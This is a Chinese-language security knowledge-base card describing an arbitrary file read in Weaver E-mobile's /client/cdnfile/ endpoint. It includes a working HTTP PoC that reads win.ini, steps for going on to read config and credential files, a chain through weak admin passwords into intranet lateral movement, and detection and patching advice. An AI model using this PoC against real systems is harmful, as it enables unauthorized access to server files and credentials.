---
id: web-generic-file-inclusion-weaver-emobile-cdnfile-win-ini-arbitrary-read
title: 泛微 E-mobile cdnfile 接口任意文件读取：/client/cdnfile/1C/Windows/win.ini 返回服务器系统文件，Linux 路径 302 时按 Windows 目标改读 win.ini
type: scenario
domain: web
path: web/generic/file-inclusion
technique: weaver-emobile-cdnfile-path-traversal-file-read
tags:
- java
- weaver
- e-mobile
- path-traversal
- arbitrary-file-read
- win.ini
- intranet
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1097
  verified_at: '2026-12-12T23:26:17+08:00'
  notes: 已对照原文与24张截图核对；图20请求GET /client/cdnfile/1C/Windows/win.ini?windows响应200/attachment/win.ini内容与卡PoC逐项一致；Linux路径302后改Windows的判断与原文一致；原文未给版本未填affected_versions；置信medium与仅单例成功相符；无比赛名/来源字段
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-weaver-emobile-cdnfile-win-ini-arbitrary-read/
draft: false
kb_aliases:
- 泛微 E-mobile 任意文件读取
- e-mobile cdnfile 文件读取
- /client/cdnfile/1C/Windows/win.ini
- E-mobile win.ini 读取
- 泛微移动办公文件读取
---

## 一句话结论

泛微 E-mobile 的 `/client/cdnfile/` 文件读取接口对路径校验不足，按公开 PoC 形态请求 `/client/cdnfile/1C/Windows/win.ini?windows` 即可让服务器把本机 `win.ini` 以附件形式返回；若读取 `etc/passwd` 等 Linux 路径得到 302，说明目标可能是 Windows 部署，改用 `win.ini` 即可确认任意文件读取是否成立。

## 原理

- **接口用途与缺陷**：E-mobile 客户端通过 `/client/cdnfile/` 路径下发 CDN/缓存文件，服务端按请求 URL 中的路径段拼接本地文件路径后读文件返回。该路径未做规范化与白名单校验，攻击者可用公开 PoC 的固定前缀形态（如 `1C/`）把系统路径带入读取逻辑。
- **响应特征**：读取成功时返回 `Content-Type: application/octet-stream`、`Content-Disposition: attachment; filename=win.ini` 与 `Content-Length`，响应体是 `win.ini` 的 `[fonts]`/`[extensions]`/`[mci extensions]` 等段落，证明返回的是服务器本地系统文件，而不是站点静态资源。
- **为什么先失败后成功**：同一请求在公网多个实例上返回 302（资源不存在/被拦截），说明成功依赖具体部署与文件是否存在。作者先按 Linux 习惯读 `etc/passwd` 返回 302，随后判断目标可能是 Windows，改读 `Windows/win.ini` 得到 200，说明「302 不是漏洞不存在，而是目标文件在该部署上不存在或路径形态不匹配」。
- **危害边界**：接口能读取 Web 进程有权限读取的文件；具体可读范围取决于部署目录、系统权限与接口对路径的处理方式。原文只演示了 `win.ini` 一个文件，未给出受影响版本与完整路径变形规则，因此本卡按「已确认的文件读取原语」记录。

## 触发条件

- 目标为泛微 E-mobile 部署，且 `/client/cdnfile/` 接口可从当前网络访问（原文在内网横向阶段成功；公网多个实例返回 302）。
- 接口对 URL 路径缺少规范化/白名单，公开 PoC 的 `1C/...` 路径形态可带出系统文件。
- Web 进程对目标文件有读权限（如 `C:\Windows\win.ini`）。
- 仅在授权测试中使用；读取系统文件属于敏感操作。

## 利用步骤

1. 识别 E-mobile：通过登录页/客户端接口路径（`/client/`、`/wui/` 等）与页面特征确认产品。
2. 先按 Linux 习惯尝试 `etc/passwd` 类路径，观察响应；若返回 302 或异常，不要直接判定漏洞不存在，考虑目标为 Windows。
3. 发送 PoC 请求 `GET /client/cdnfile/1C/Windows/win.ini?windows`，检查是否返回 200、`Content-Disposition: attachment` 与 `win.ini` 内容。
4. 确认成立后，按同一路径形态替换目标文件名，读取其他配置文件/账号材料；用响应头与内容判断读取结果。
5. 若同时掌握 E-mobile 后台弱口令，可结合后台功能与配置文件进一步扩大影响（原文即先弱口令进后台再验证该接口）。

## PoC

```http
GET /client/cdnfile/1C/Windows/win.ini?windows HTTP/1.1
Host: target
Accept-Language: zh-CN,zh;q=0.7,zh-TW;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
```

成功响应特征（原文截图）：

```http
HTTP/1.1 200
Content-Disposition: attachment; filename=win.ini; filename*=utf-8''win.ini
Content-Type: application/octet-stream
Content-Length: 92

[fonts]
[extensions]
[mci extensions]
[files]
[Mail]
```

说明：`1C` 为公开 PoC 的固定路径前缀；`?windows` 为原文请求中携带的查询串。不同部署可能需要调整路径前缀与文件名。

## 变体与关联

- 同类泛微产品文件读取：`web-generic-file-inclusion-weaver-e10-0981-dash-path-traversal-read`（E10 的 0981- 编码绕 `..`），产品与接口不同。
- 变体：目标为 Linux 部署时按相同接口形态尝试对应系统路径（`etc/passwd`、应用配置等），以实际响应为准；Windows 部署还可尝试 `boot.ini`、应用配置文件。
- 组合链：E-mobile 后台弱口令 → 后台内验证文件读取 → 读取配置文件/账号材料 → 内网横向（原文的演练路径）。
- 边界：公网多个实例对该请求返回 302，说明可利用性受部署、补丁与文件存在性影响，不能仅凭单一 302 否定。

## 检测与防御

- 升级 E-mobile 到修复版本；无法升级时在反向代理/WAF 层限制 `/client/cdnfile/` 的未授权访问与异常路径。
- 修复思路：对 `cdnfile` 请求路径做规范化（realpath）并强制前缀校验，拒绝 `..`、绝对路径与系统路径关键字（`win.ini`、`boot.ini`、`etc/passwd`）；只允许下发白名单目录内的文件。
- 检测特征：访问 `/client/cdnfile/` 且路径中出现 `..`、`Windows/`、`win.ini`、`boot.ini`、`etc/passwd` 等；同一来源在 302 后快速改用 Windows 路径探测；响应为 `application/octet-stream` 且内容为系统配置文件。
- 排查：检查 Web 访问日志中 `/client/cdnfile/` 的异常请求与下载量，确认是否读取过系统/配置文件；发现后重置相关凭据并排查横向痕迹。
